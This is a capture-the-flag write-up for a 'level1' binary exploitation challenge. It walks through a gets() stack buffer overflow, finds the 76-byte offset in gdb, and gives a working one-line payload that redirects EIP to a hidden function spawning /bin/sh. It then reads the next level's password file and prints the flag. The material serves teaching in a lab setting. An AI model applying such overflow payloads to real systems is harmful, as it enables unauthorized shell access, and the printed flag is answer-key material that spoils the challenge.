# level1

---

```text
Level 1: Buffer Overflow (EIP Redirect)
1. Vulnerability Analysis

Vulnerable Function: The binary uses gets(), which does not perform bounds checking on user input.


Hidden Function: The binary contains a function named run at memory address 08048444 that executes system("/bin/sh").


Goal: Overwrite the Instruction Pointer (EIP) on the stack to redirect the program to the run function instead of returning normally to main.

2. Finding the Offset
Through debugging in gdb, we tested different input lengths to see when the program crashes:

76 bytes: The program returns normally, meaning 76 bytes fill the buffer and saved registers exactly.

80+ bytes: The program crashes. Specifically, an input of 86 bytes caused a Segmentation Fault at 0x41414141 ('AAAA'), confirming we have control over the return address.

3. The Exploit
The payload consists of 76 bytes of padding followed by the address of run in Little Endian format:

Command:

Bash
(python -c "print 'A' * 76 + '\x44\x84\x04\x08'"; cat) | ./level1
4. Results
The program prints: Good... Wait what?.

The cat command keeps the pipe open, allowing you to interact with the newly spawned shell.

Flag Location: /home/user/level2/.pass

cat /home/user/level2/.pass
53a4a712787f40ec66c3c26c1f4b164dcad5552b038bb0addd69bf5bf6fa8e77
```
